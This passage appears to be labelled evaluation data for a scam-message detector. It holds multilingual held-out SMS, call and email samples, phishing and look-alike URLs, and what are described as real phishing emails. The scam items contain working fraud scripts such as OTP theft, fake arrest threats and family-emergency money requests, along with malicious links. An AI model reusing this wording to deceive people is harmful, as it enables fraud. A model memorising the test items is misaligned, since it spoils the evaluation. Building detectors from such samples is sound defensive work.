    {'name': 'Language (held-out) 3: Le llamamos del IRS. Tiene una deuda pen', 'label': 'scam', 'mode': 'call', 'sender': '+1 305 555 0199', 'subject': '', 'body': 'Le llamamos del IRS. Tiene una deuda pendiente y hay una orden de arresto contra usted. Debe pagar hoy mismo con tarjetas de regalo.'},
    {'name': 'Language (held-out) 4: Oye, ¿me pasas la receta de la paella qu', 'label': 'safe', 'mode': 'sms', 'sender': 'Carlos', 'subject': '', 'body': 'Oye, ¿me pasas la receta de la paella que hiciste el sábado? Estaba buenísima.'},
    {'name': 'Language (held-out) 5: Su estado de cuenta de septiembre ya est', 'label': 'safe', 'mode': 'email', 'sender': 'Banco Santander <avisos@santander.com.mx>', 'subject': 'Estado de cuenta', 'body': 'Su estado de cuenta de septiembre ya está disponible en la app. Santander nunca le pedirá su clave por correo.'},
    {'name': 'Language (held-out) 6: آپ کا جاز کیش اکاؤنٹ بند کر دیا گیا ہے۔ ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 345 7654321', 'subject': '', 'body': 'آپ کا جاز کیش اکاؤنٹ بند کر دیا گیا ہے۔ دوبارہ فعال کرنے کے لیے آپ کو موصول ہونے والا کوڈ ہمیں بتائیں۔'},
    {'name': 'Language (held-out) 7: میں ایف آئی اے سے بات کر رہا ہوں۔ آپ کے ', 'label': 'scam', 'mode': 'call', 'sender': '+92 51 1234567', 'subject': '', 'body': 'میں ایف آئی اے سے بات کر رہا ہوں۔ آپ کے نام پر مقدمہ درج ہے، گرفتاری سے بچنے کے لیے فوری رقم جمع کرائیں۔'},
    {'name': 'Language (held-out) 8: کل کرکٹ میچ کتنے بجے ہے؟ میں بھی آنا چاہ', 'label': 'safe', 'mode': 'sms', 'sender': 'Bhai', 'subject': '', 'body': 'کل کرکٹ میچ کتنے بجے ہے؟ میں بھی آنا چاہتا ہوں۔'},
    {'name': 'Language (held-out) 9: Mubarak ho! Aap ka number Jeeto Pakistan', 'label': 'scam', 'mode': 'sms', 'sender': '+92 333 0000000', 'subject': '', 'body': 'Mubarak ho! Aap ka number Jeeto Pakistan ki qurandazi mein inaam jeet gaya hai. 2000 rupay fees easypaisa par bhejein.'},
    {'name': 'Language (held-out) 10: Yaar kal office kitne baje pohanchna hai', 'label': 'safe', 'mode': 'sms', 'sender': 'Ahmed', 'subject': '', 'body': 'Yaar kal office kitne baje pohanchna hai? Meeting 10 baje hai na?'},
    {'name': 'Language (held-out) 11: पीएम किसान योजना: आपकी 6000 रुपये की किस', 'label': 'scam', 'mode': 'sms', 'sender': 'AX-PMKISN', 'subject': '', 'body': 'पीएम किसान योजना: आपकी 6000 रुपये की किस्त रुकी हुई है। तुरंत भुगतान प्राप्त करने के लिए 99 रुपये शुल्क यूपीआई से भेजें।'},
    {'name': 'Language (held-out) 12: मैं सीबीआई अधिकारी बोल रहा हूँ, आप डिजिट', 'label': 'scam', 'mode': 'call', 'sender': '+91 98765 43210', 'subject': '', 'body': 'मैं सीबीआई अधिकारी बोल रहा हूँ, आप डिजिटल अरेस्ट में हैं। किसी को मत बताइए और तुरंत पैसे ट्रांसफर कीजिए।'},
    {'name': 'Language (held-out) 13: बेटा खाना खा लिया? शाम को फ़ोन करना।', 'label': 'safe', 'mode': 'sms', 'sender': 'Mummy', 'subject': '', 'body': 'बेटा खाना खा लिया? शाम को फ़ोन करना।'},
    {'name': 'Language (held-out) 14: आपके खाते से 500 रुपये डेबिट हुए। यदि यह', 'label': 'safe', 'mode': 'sms', 'sender': 'JM-HDFCBK', 'subject': '', 'body': 'आपके खाते से 500 रुपये डेबिट हुए। यदि यह आपने नहीं किया तो बैंक की आधिकारिक हेल्पलाइन पर कॉल करें।'},
    {'name': 'Language (held-out) 15: مبروك! لقد ربحت جائزة بقيمة 10000 ريال. ', 'label': 'scam', 'mode': 'sms', 'sender': '+966 55 123 4567', 'subject': '', 'body': 'مبروك! لقد ربحت جائزة بقيمة 10000 ريال. ادفع رسوم التحويل الآن لاستلامها.'},
    {'name': 'Language (held-out) 16: هل ستأتي إلى العشاء الليلة؟', 'label': 'safe', 'mode': 'sms', 'sender': 'Sara', 'subject': '', 'body': 'هل ستأتي إلى العشاء الليلة؟'},
    {'name': 'Language (held-out) 17: Votre compte Ameli a été suspendu. Cliqu', 'label': 'scam', 'mode': 'sms', 'sender': '+33 6 12 34 56 78', 'subject': '', 'body': 'Votre compte Ameli a été suspendu. Cliquez sur le lien pour mettre à jour vos informations immédiatement.'},
    {'name': 'Language (held-out) 18: Seu CPF foi bloqueado. Pague a taxa de r', 'label': 'scam', 'mode': 'sms', 'sender': '+55 11 91234 5678', 'subject': '', 'body': 'Seu CPF foi bloqueado. Pague a taxa de regularização via PIX hoje mesmo para evitar processo.'},
    {'name': 'Language (held-out set 2) 1: Su código de verificación es 482913. No ', 'label': 'safe', 'mode': 'sms', 'sender': 'BancoAzteca', 'subject': '', 'body': 'Su código de verificación es 482913. No lo comparta con nadie, ni con personal del banco.'},
    {'name': 'Language (held-out set 2) 2: Su paquete fue entregado hoy a las 14:32', 'label': 'safe', 'mode': 'sms', 'sender': 'Amazon', 'subject': '', 'body': 'Su paquete fue entregado hoy a las 14:32. Gracias por comprar con nosotros.'},
    {'name': 'Language (held-out set 2) 3: Hola, soy tu hijo, perdí mi celular y es', 'label': 'scam', 'mode': 'sms', 'sender': '+57 300 555 1212', 'subject': '', 'body': 'Hola, soy tu hijo, perdí mi celular y este es mi nuevo número. Tuve un accidente, necesito que me transfieras dinero hoy, no le digas a papá.'},
    {'name': 'Language (held-out set 2) 4: Felicidades! Ha sido seleccionado para r', 'label': 'scam', 'mode': 'sms', 'sender': '+1 786 555 0142', 'subject': '', 'body': 'Felicidades! Ha sido seleccionado para recibir un bono del gobierno de $1,200. Verifique sus datos aquí: https://bono-gobierno.co/registro'},
    {'name': 'Language (held-out set 2) 5: آپ کا تصدیقی کوڈ 5521 ہے۔ یہ کوڈ کسی کے ', 'label': 'safe', 'mode': 'sms', 'sender': 'UBL', 'subject': '', 'body': 'آپ کا تصدیقی کوڈ 5521 ہے۔ یہ کوڈ کسی کے ساتھ شیئر نہ کریں۔'},
    {'name': 'Language (held-out set 2) 6: آپ کا پارسل کسٹم میں روکا گیا ہے۔ ڈیلیور', 'label': 'scam', 'mode': 'sms', 'sender': 'TCS', 'subject': '', 'body': 'آپ کا پارسل کسٹم میں روکا گیا ہے۔ ڈیلیوری کے لیے 350 روپے فیس فوری ادا کریں: http://tcs-delivery-pk.top'},
    {'name': 'Language (held-out set 2) 7: Main Jazz company se bol raha hoon, aap ', 'label': 'scam', 'mode': 'call', 'sender': '+92 21 3456789', 'subject': '', 'body': 'Main Jazz company se bol raha hoon, aap ka SIM band hone wala hai. Tasdeeq ke liye jo code aaya hai woh bata dein.'},
    {'name': 'Language (held-out set 2) 8: Bhai main pohanch gaya, kal milte hain i', 'label': 'safe', 'mode': 'sms', 'sender': 'Bhai', 'subject': '', 'body': 'Bhai main pohanch gaya, kal milte hain inshallah.'},
    {'name': 'Language (held-out set 2) 9: आपका ओटीपी 734512 है। इसे किसी के साथ शे', 'label': 'safe', 'mode': 'sms', 'sender': 'AD-HDFCBK', 'subject': '', 'body': 'आपका ओटीपी 734512 है। इसे किसी के साथ शेयर न करें। - HDFC बैंक'},
    {'name': 'Language (held-out set 2) 10: बधाई हो! आपने कौन बनेगा करोड़पति लॉटरी म', 'label': 'scam', 'mode': 'sms', 'sender': '+91 70000 12345', 'subject': '', 'body': 'बधाई हो! आपने कौन बनेगा करोड़पति लॉटरी में 25 लाख रुपये जीते हैं। इनाम पाने के लिए 5000 रुपये शुल्क भेजें।'},
    {'name': 'Language (held-out set 2) 11: नमस्ते, मैं कूरियर कंपनी से बोल रहा हूँ।', 'label': 'scam', 'mode': 'call', 'sender': '+91 80 1234 5678', 'subject': '', 'body': 'नमस्ते, मैं कूरियर कंपनी से बोल रहा हूँ। आपके नाम के पार्सल में ड्रग्स मिले हैं, पुलिस केस बनेगा। तुरंत पैसे ट्रांसफर करें।'},
    {'name': 'Language (held-out set 2) 12: कल शाम को पार्टी में आ रहे हो ना? केक मै', 'label': 'safe', 'mode': 'sms', 'sender': 'Priya', 'subject': '', 'body': 'कल शाम को पार्टी में आ रहे हो ना? केक मैं ला रही हूँ।'},
    {'name': 'Language (held-out set 2) 13: Votre colis est en attente. Des frais de', 'label': 'scam', 'mode': 'sms', 'sender': 'La Poste', 'subject': '', 'body': 'Votre colis est en attente. Des frais de livraison de 1,45 EUR sont requis : https://laposte-suivi.info'},
    {'name': 'Language (held-out set 2) 14: Olá! A sua encomenda está retida na alfâ', 'label': 'scam', 'mode': 'sms', 'sender': '+351 912 345 678', 'subject': '', 'body': 'Olá! A sua encomenda está retida na alfândega. Pague a taxa de 2,99 EUR em https://ctt-entrega.top'},
    {'name': 'Language (held-out set 2) 15: Filho, não esquece de comprar pão quando', 'label': 'safe', 'mode': 'sms', 'sender': 'Mãe', 'subject': '', 'body': 'Filho, não esquece de comprar pão quando voltar.'},
    {'name': 'Language (held-out set 2) 16: تم إيقاف حسابك البنكي. يرجى إرسال رمز ال', 'label': 'scam', 'mode': 'sms', 'sender': '+971 50 123 4567', 'subject': '', 'body': 'تم إيقاف حسابك البنكي. يرجى إرسال رمز التحقق الذي وصلك لإعادة التفعيل فوراً.'},
    {'name': 'Language (held-out set 3) 1: Santander: su clave de acceso temporal e', 'label': 'safe', 'mode': 'sms', 'sender': 'Santander', 'subject': '', 'body': 'Santander: su clave de acceso temporal es 9931. Nunca la comparta. Si no la solicitó, ignore este mensaje.'},
    {'name': 'Language (held-out set 3) 2: Mamá, se me rompió el teléfono, este es ', 'label': 'scam', 'mode': 'sms', 'sender': '+34 722 000 111', 'subject': '', 'body': 'Mamá, se me rompió el teléfono, este es mi número nuevo. ¿Me puedes hacer una transferencia urgente? Te lo devuelvo mañana.'},
    {'name': 'Language (held-out set 3) 3: Le hablamos de Migración. Hay un problem', 'label': 'scam', 'mode': 'call', 'sender': '+1 915 555 0177', 'subject': '', 'body': 'Le hablamos de Migración. Hay un problema con sus documentos y una orden de arresto. Para evitarlo debe pagar hoy una multa con tarjetas de regalo.'},
    {'name': 'Language (held-out set 3) 4: آپ کا ون ٹائم پاس ورڈ 6612 ہے۔ بینک کبھی', 'label': 'safe', 'mode': 'sms', 'sender': 'Meezan Bank', 'subject': '', 'body': 'آپ کا ون ٹائم پاس ورڈ 6612 ہے۔ بینک کبھی یہ کوڈ نہیں مانگتا، کسی کو نہ بتائیں۔'},
    {'name': 'Language (held-out set 3) 5: امی میرا فون گم ہو گیا ہے یہ نیا نمبر ہے', 'label': 'scam', 'mode': 'sms', 'sender': '+92 311 9876543', 'subject': '', 'body': 'امی میرا فون گم ہو گیا ہے یہ نیا نمبر ہے۔ ہسپتال میں ہوں، فوری 20000 روپے ایزی پیسہ کر دیں، ابو کو مت بتانا۔'},
    {'name': 'Language (held-out set 3) 6: Aap ka order dispatch ho gaya hai aur ka', 'label': 'safe', 'mode': 'sms', 'sender': 'Daraz', 'subject': '', 'body': 'Aap ka order dispatch ho gaya hai aur kal tak deliver ho jayega. Shukriya!'},
    {'name': 'Language (held-out set 3) 7: Aap ka parcel custom mein ruka hua hai. ', 'label': 'scam', 'mode': 'sms', 'sender': '+92 302 1112223', 'subject': '', 'body': 'Aap ka parcel custom mein ruka hua hai. 500 rupay fees jama karayen warna wapas chala jayega.'},
    {'name': 'Language (held-out set 3) 8: SBI: आपका लॉगिन ओटीपी 120934 है। बैंक कभ', 'label': 'safe', 'mode': 'sms', 'sender': 'SBI', 'subject': '', 'body': 'SBI: आपका लॉगिन ओटीपी 120934 है। बैंक कभी ओटीपी नहीं माँगता, इसे किसी को न बताएं।'},
    {'name': 'Language (held-out set 3) 9: आपका बिजली कनेक्शन आज रात 9:30 बजे काट द', 'label': 'scam', 'mode': 'sms', 'sender': '+91 99887 66554', 'subject': '', 'body': 'आपका बिजली कनेक्शन आज रात 9:30 बजे काट दिया जाएगा। तुरंत इस नंबर पर कॉल करें और भुगतान करें।'},
    {'name': 'Language (held-out set 3) 10: Bonjour, activité inhabituelle détectée ', 'label': 'scam', 'mode': 'sms', 'sender': '+33 7 55 44 33 22', 'subject': '', 'body': 'Bonjour, activité inhabituelle détectée sur votre compte. Confirmez vos informations via ce lien pour éviter le blocage : https://secure-banque.info'},
    # — links and QR codes (mode "link") —
    {'name': 'Link (held-out) 1: https://www.paypal.com.account-review.help/si', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://www.paypal.com.account-review.help/signin'},
    {'name': 'Link (held-out) 2: http://secure-chase.com-login.icu/verify?id=8', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'http://secure-chase.com-login.icu/verify?id=88213'},
    {'name': 'Link (held-out) 3: https://usps.com@track-redelivery.top/pay', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://usps.com@track-redelivery.top/pay'},
    {'name': 'Link (held-out) 4: https://wallet-connect-airdrop.pages.dev/clai', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://wallet-connect-airdrop.pages.dev/claim'},
    {'name': 'Link (held-out) 5: https://metamask-io-restore.web.app/seed', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://metamask-io-restore.web.app/seed'},
    {'name': 'Link (held-out) 6: https://amazon-refund-billing-support.com/', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://amazon-refund-billing-support.com/'},
    {'name': 'Link (held-out) 7: https://bit.ly/3xYzAbC', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://bit.ly/3xYzAbC'},
    {'name': 'Link (held-out) 8: http://45.133.1.92:8080/bank/login.php', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'http://45.133.1.92:8080/bank/login.php'},
    {'name': 'Link (held-out) 9: https://www.google.com/url?q=https://netflix-', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://www.google.com/url?q=https://netflix-billing-update.xyz/account'},
    {'name': 'Link (held-out) 10: https://ezpass-toll-unpaid.com/pay-now', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://ezpass-toll-unpaid.com/pay-now'},
    {'name': 'Link (held-out) 11: upi://pay?pa=refund.helpdesk@ybl&pn=Refund%20', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'upi://pay?pa=refund.helpdesk@ybl&pn=Refund%20Desk&am=4999'},
    {'name': 'Link (held-out) 12: https://docs.google.com/forms/d/e/1FAIpQLSf-p', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://docs.google.com/forms/d/e/1FAIpQLSf-paypal-verify/viewform'},
    {'name': 'Link (held-out) 13: https://www.amazon.com/gp/your-account/order-', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://www.amazon.com/gp/your-account/order-history'},
    {'name': 'Link (held-out) 14: https://www.chase.com/personal/checking', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://www.chase.com/personal/checking'},
    {'name': 'Link (held-out) 15: https://github.com/anthropics/claude-code', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://github.com/anthropics/claude-code'},
    {'name': 'Link (held-out) 16: https://en.wikipedia.org/wiki/Phishing', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://en.wikipedia.org/wiki/Phishing'},
    {'name': 'Link (held-out) 17: https://www.irs.gov/payments', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://www.irs.gov/payments'},
    {'name': 'Link (held-out) 18: https://mohsin-portfolio.netlify.app/', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://mohsin-portfolio.netlify.app/'},
    {'name': 'Link (held-out) 19: https://zoom.us/j/9876543210?pwd=abc123', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://zoom.us/j/9876543210?pwd=abc123'},
    {'name': 'Link (held-out) 20: https://www.daraz.pk/products/phone-case-i123', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://www.daraz.pk/products/phone-case-i1234.html'},
    {'name': 'Link (held-out) 21: https://maps.google.com/?q=Alexandria+VA', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://maps.google.com/?q=Alexandria+VA'},
    {'name': 'Link (held-out) 22: https://accounts.google.com/signin/v2/identif', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://accounts.google.com/signin/v2/identifier'},
    {'name': 'Link: Cyrillic look-alike PayPal', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'https://раураl.com/signin'},
    {'name': 'Link: genuine PayPal sign-in', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'https://www.paypal.com/signin'},
    {'name': 'Link: shop UPI QR (genuine)', 'label': 'safe', 'mode': 'link', 'sender': '', 'body': 'upi://pay?pa=chaiwala@okaxis&pn=Sharma%20Tea%20Stall&am=40'},
    {'name': 'Link: QR on an email asking to re-verify (quishing)', 'label': 'scam', 'mode': 'link', 'sender': '', 'body': 'QR code: https://microsoft-365-verify.firebaseapp.com/login?user=ali'},
    {'name': 'Message with a redirect-wrapped link', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Your package is held. Pay the fee: https://www.google.com/url?q=https%3A%2F%2Fusps-redelivery-fee.top%2Fpay'},
    # — real emails sent to the author (Oct 2026), plus genuine look-alikes —
    {'name': "Email: fake WhatsApp 'request for correspondence' (real, Oct 2026)", 'label': 'scam', 'mode': 'email', 'sender': 'Whats App <yoalbl@bilfohau.my>', 'subject': 'You have been sent a request for correspondence', 'body': 'WhatsApp. You have been sent a request for correspondence. Open. You received this notification because you were sent a correspondence request. If you no longer wish to receive email notifications, unsubscribe here. Get the WhatsApp app: GPlay AppStore', 'headers': {'reply_to': 'onimtmxgyj@rambler.ru'}},
    {'name': 'Email: fake SiriusXM payment failure (real, Oct 2026)', 'label': 'scam', 'mode': 'email', 'sender': 'SiriusXM', 'subject': 'jlee4817.mail, Your Account "Sirius XM "Will Be Removed Today', 'body': 'Payment attempt failure while renewing your subscription for Siriusxm. Your SXM Subscription Has Expired Today! Dear Customer, We Failed To Renew Your SXM Membership. Name: jlee4817.mail. Subscription ID: ID#66319089-428. We tried to renew your subscription at the end of each billing cycle, but your monthly payment has failed. If you wish to renew your subscription click on the link below. UPDATE MY PAYMENT DETAILS'},
    {'name': "Email PDF: fake cloud storage 'payment declined' (real, Oct 2026)", 'label': 'scam', 'mode': 'email', 'sender': '𝗣aym𝗲nt_Declin𝗲d <jlee4817.mail.5804@ycmoggbfves.event-manager.hiartomaro.my.id>', 'subject': 'jlee4817.mail, Your Cloud Account has been locked on 10-20-2026. Your photos and videos will be removed!⚠ .', 'body': "Payment Issue - Cloud Storage\nDear User,\nWe encountered an issue while attempting to renew your Cloud Storage subscription.\nUnfortunately, your payment method has expired. To ensure your Cloud continues without interruption, please update your payment details.\n96% Storage Used\nSubscription ID: 9764493\nProduct: Cloud Storage Premium\nExpiration Date: 10-20-2026\nYou may not be able to send or receive emails. To continue using cloud services, please free up space or upgrade your storage. Your files are safe for now, but may be deleted if the cloud is not refreshed.\nUpgrade now and get an extra 50 GB bonus storage. Don't wait!\nThis special offer expires in 4 minutes et 39 seconds\nUpdate Payment Details\n\nLinks in this email:\nhttps://storage.googleapis.com/betweenthemiseasy/trustedbycommunities.html#4qgMnm253932bPIU1532airoeihdel2247", 'headers': {'to': 'jlee4817.mail@gmail.com'}, 'expect_category': 'Billing / subscription scam'},
    {'name': "Email PDF: 'Harvard reveals' miracle eye cure (real, Oct 2026)", 'label': 'scam', 'mode': 'email', 'sender': '20/20 𝚅𝚒𝚜𝚒𝚘𝚗 𝚆𝚒𝚛𝚎 <jlee4817.mail.1404@rcwfbvocaxy.power-sprint.sozagivaefic.web.id>', 'subject': 'Blurry vision or cataracts? Harvard reveals simple home protocol', 'body': 'If your vision is getting blurry or you suffer from cataracts, read this immediately.\nMillions of Americans are told that failing eyesight, glaucoma, and optic nerve damage are permanent consequences of aging.\nGroundbreaking research from the Harvard Medical School Department of Ophthalmology has proven that vision loss can be completely reversed at home without surgeries, painful eye injections, or expensive glasses.\nA simple 10-second morning protocol that rejuvenates 96% of damaged eye cells.\nThe unedited CBS News presentation reveals the exact step-by-step instructions:\nWatch the Harvard vision restoration video here >>\n\nLinks in this email:\nhttps://storage.googleapis.com/betweenthemiseasy/trustedbycommunities.html#4vnbTu253015ubRG4108', 'headers': {'to': 'jlee4817.mail@gmail.com'}, 'expect_category': 'Health / miracle-cure spam'},
    {'name': "Email PDF: fake Messenger 'someone nearby wants to chat' (real, Oct 2026)", 'label': 'scam', 'mode': 'email', 'sender': '🟣 Messenger <wyct@pluzovolee.my>', 'subject': 'Reply to an important message', 'body': 'messenger New activity\nYou have 1 new message request\nSomeone connected to your area and mutual contacts wants to reach you.\nAnna\nSuggested from nearby people\n2 mutual connections\nHi, I think I saw your comment before and then your profile popped up here. You seem familiar Want to chat?\nOpen in Messenger\nReview request\n\nLinks in this email:\nhttp://66vp8yv57rw7q1.pluzovolee.my/cck6p?a6sAFg3nbpVRLxlGNQ6Li9T16e9%2FmkNFjEiHy3Ni9QR9QY2pqimFVLWeTHxyQbOnLWecf8xJvrhXSfFHl5k7PDjFYIw8pthlPc%2BhqX8KuvjnSc5UlSNx5NilKbUf', 'headers': {'reply_to': 'Reply <onimtmxgyj@rambler.ru>', 'to': 'jlee4817.mail@gmail.com'}},
    {'name': 'Email PDF: genuine Trailhead Biosystems form receipt (tracking links)', 'label': 'safe', 'mode': 'email', 'sender': 'Trailhead Biosystems <hello@trailbio.com>', 'subject': 'Trailhead Biosystems Form Submission', 'body': "Hello Jordan,\nThank you for filling out the Trailhead Biosystems online contact form.\nJust so you know - we've opened a ticket for you to track our team's progress on your request.\nYou can use the email address used on the form (jlee4817.mail@gmail.com) to log into the system at the link below:\nhttps://go.trailbio.com/tickets-view\nRequest details\nContact email: jlee4817.mail@gmail.com\nBest,\nThe Trailhead Team\n\nLinks in this email:\nhttps://go.trailbio.com/e3t/Ctc/I9+113/d4GKvt04/MWrs--Qk764VMNdXh6grZXRW5g6HvJ5WkyLHN7dHCv23lYM-W6N1vHY6lZ3pXW58c3983l-9jBW97Y2k55dWQFMW1zrR_g1kS5T7W8Cpj308JnxQtW2QrTbg7TBYMRW27JXQv3yzX52W1TJh-b2TQlbHW7lwTmG3hzdGvW8Q_HM87txfXPW19GX5S8x\nhttps://go.trailbio.com/hs/preferences-center/en/direct?data=W2nXS-N30h-MwW4rFt_L34yL58W3VP8KQ4r72fwW4klYB73Fd1dDW45QpFs24-nXVW2KFfrs2RMl0fW3S-pzx3JRpd9W1VytzP1QjfkvW2HDGkk38cS9jW4tzx2Y2YPHGBW2v-yJh3D_dBmW1QCWFZ2vCZrbW2t7z7g2qQmvHW1S1WtC3d2JNMW1Q2wvb2HTZ9CW255qhg385cJk", 'headers': {'reply_to': 'hello@trailbio.com', 'to': 'jlee4817.mail@gmail.com'}},
    {'name': "PDF: genuine IT Specialist job description (benefits list, 'Nobel Prize')", 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': "IT Specialist. Full Time, Beachwood, OH. Remote. $70,000-$75,000 per year. About Us: Trailhead Biosystems merges developmental biology and cell therapeutics with cutting-edge hardware. Building on Dr. Yamanaka's Nobel Prize-winning iPSC technology, we unlock the potential of human iPSC lines. Responsibilities: administer Microsoft 365, endpoint protection, MFA enforcement and conditional-access policies; access revoked immediately upon staff or contractor departure; manage email authentication controls (SPF, DKIM, DMARC) and anti-phishing policies. Benefits: 401(k), 401(k) matching, Dental insurance, Health insurance, Life insurance, Paid time off, Parental leave, Vision insurance. Preferred Qualifications: exposure to securing AI/LLM tooling."},
    {'name': 'Email: genuine newsletter in plain Messenger-named paper', 'label': 'safe', 'mode': 'email', 'sender': 'The Daily Messenger <news@dailymessenger.com>', 'subject': "Today's headlines", 'body': "Good morning. Here are today's top local stories: https://www.dailymessenger.com/news"},
    {'name': 'Email: genuine iCloud storage almost full', 'label': 'safe', 'mode': 'email', 'sender': 'iCloud <noreply@email.apple.com>', 'subject': 'Your iCloud storage is almost full', 'body': 'Hi Jordan, your iCloud storage is almost full. You can upgrade to iCloud+ in Settings on your iPhone, or manage your storage at any time.'},
    {'name': 'WhatsApp: task scam (like videos, Telegram receptionist)', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (213) 555-0187', 'body': 'Hello dear, I am Linda from Amazon recruitment team\n\nWe have a remote part time job, earn $300-$800 daily just liking videos\n\nContact our receptionist on Telegram to start: https://t.me/amz_task_hr\nSend your name and age', 'expect_category': 'Job / recruitment scam'},
    {'name': "WhatsApp: 'Hi Mum, new number' money request", 'label': 'scam', 'mode': 'sms', 'sender': '+44 7700 900123', 'body': "Hi mum, I dropped my phone in the toilet, this is my new number. Can you transfer £480 to pay a bill urgently? I'll pay you back tomorrow x", 'expect_category': 'Family-emergency scam'},
    {'name': "WhatsApp: Urdu-English 'new number' JazzCash request", 'label': 'scam', 'mode': 'sms', 'sender': 'Mom', 'body': 'Hi beta, I lost my phone, this is my new number\n\nCan you send me Rs 50,000 urgently on JazzCash 03001234567? I will return tomorrow'},
    {'name': "WhatsApp: code 'sent by mistake' takeover", 'label': 'scam', 'mode': 'sms', 'sender': '+234 803 555 0142', 'body': "Hi, sorry I sent you a 6 digit code by mistake, please can you send it to me? It's urgent", 'expect_category': 'Account or code (OTP) scam'},
    {'name': 'Instagram DM: fake copyright appeal', 'label': 'scam', 'mode': 'sms', 'sender': 'meta.support.appeal', 'body': 'Your account has been flagged for copyright infringement. Submit an appeal within 24 hours or your account will be permanently disabled: https://meta-appeal-center.com/form'},
    {'name': "Messenger: 'is this you in this video?'", 'label': 'scam', 'mode': 'sms', 'sender': 'Alex', 'body': 'is this you in this video?? 😳 https://bit.ly/3xYzAbc'},
    {'name': "WhatsApp: friend's genuine new number", 'label': 'safe', 'mode': 'sms', 'sender': '+1 571 555 0110', 'body': "Hey it's Sam, this is my new number, save it! See you Saturday at the game"},
    {'name': 'LinkedIn/WhatsApp: genuine recruiter', 'label': 'safe', 'mode': 'sms', 'sender': 'Priya Shah', 'body': "Hi Jordan, I'm a recruiter at Deloitte. Are you open to a cybersecurity analyst role in Arlington? Happy to share the job description and set up a call."},
    {'name': 'WhatsApp: family chat', 'label': 'safe', 'mode': 'sms', 'sender': 'Mom', 'body': "Hi beta, did you eat? Call me when you're free. I like videos about cooking, I'll send you one"},
    {'name': 'WhatsApp: genuine registration code', 'label': 'safe', 'mode': 'sms', 'sender': 'WhatsApp', 'body': "Your WhatsApp code: 123-456. You can also tap on this link to verify your phone: v.whatsapp.com/123456. Don't share this code with others"},
    {'name': 'Chat: borrowed book', 'label': 'safe', 'mode': 'sms', 'sender': 'Sam', 'body': "Can you send it back to me when you're done with the book? No rush"},
    {'name': "DM (set 2): Hi! I'm Sarah, HR at TikTok Shop. Part time onli", 'label': 'scam', 'mode': 'sms', 'sender': '+62 812 3456 7890', 'body': "Hi! I'm Sarah, HR at TikTok Shop. Part time online job: rating products from home, earn 200-500 USD per day. Interested? Reply YES"},
    {'name': 'DM (set 2): Hello mom, new number, my old phone broke. Need ', 'label': 'scam', 'mode': 'sms', 'sender': '+1 (646) 555-0199', 'body': 'Hello mom, new number, my old phone broke. Need help paying a bill today, can you send $650 via Zelle? Will explain later'},
    {'name': 'DM (set 2): Hey bro I accidentally sent my verification code', 'label': 'scam', 'mode': 'sms', 'sender': 'Daniel', 'body': 'Hey bro I accidentally sent my verification code to your number, can you forward it to me? 🙏'},
    {'name': 'DM (set 2): Your Instagram account has been reported for vio', 'label': 'scam', 'mode': 'sms', 'sender': 'instagram_help_desk', 'body': 'Your Instagram account has been reported for violating our community guidelines and will be deleted in 24 hours. Verify here: https://instagram-verify-badge.com/appeal'},
    {'name': 'DM (set 2): OMG look who i found in this video 😱 https://tin', 'label': 'scam', 'mode': 'sms', 'sender': 'Maria', 'body': 'OMG look who i found in this video 😱 https://tinyurl.com/vid-xx9'},
    {'name': 'DM (set 2): Good day, I am investment mentor. Our members ge', 'label': 'scam', 'mode': 'sms', 'sender': '+44 7911 123456', 'body': 'Good day, I am investment mentor. Our members get guaranteed returns of 15% weekly with crypto trading. Join our WhatsApp group'},
    {'name': 'DM (set 2): Your page will be permanently disabled due to co', 'label': 'scam', 'mode': 'sms', 'sender': 'Facebook Security', 'body': 'Your page will be permanently disabled due to copyright infringement. Submit an appeal: https://fb-copyright-help.net'},
    {'name': 'DM (set 2): Salam bhai, this is my new number, old one stopp', 'label': 'safe', 'mode': 'sms', 'sender': 'Ahmed', 'body': 'Salam bhai, this is my new number, old one stopped working. Eid mubarak!'},
    {'name': 'DM (set 2): Practice moved to 6pm. Please send the code for ', 'label': 'safe', 'mode': 'sms', 'sender': 'Coach Mike', 'body': 'Practice moved to 6pm. Please send the code for the gym door back to me after you lock up, thanks'},
    {'name': 'DM (set 2): Just a reminder that your story highlights are r', 'label': 'safe', 'mode': 'sms', 'sender': 'Instagram', 'body': 'Just a reminder that your story highlights are ready to view.'},
    {'name': 'DM (set 2): Haha I was rating restaurants on Yelp all day. W', 'label': 'safe', 'mode': 'sms', 'sender': 'Lena', 'body': 'Haha I was rating restaurants on Yelp all day. Want to get dinner Friday?'},
    {'name': "DM (set 2): Hi it's Jess from the leasing office, your packa", 'label': 'safe', 'mode': 'sms', 'sender': '+1 703 555 0144', 'body': "Hi it's Jess from the leasing office, your package arrived. Pick it up anytime before 7"},
    {'name': 'DM (set 3): Assalam o alaikum! Online part time job availabl', 'label': 'scam', 'mode': 'sms', 'sender': '+92 315 7654321', 'body': 'Assalam o alaikum! Online part time job available, simple tasks on your mobile, earn Rs 3000 to 8000 daily. Contact our HR manager: wa.me/923157654321'},
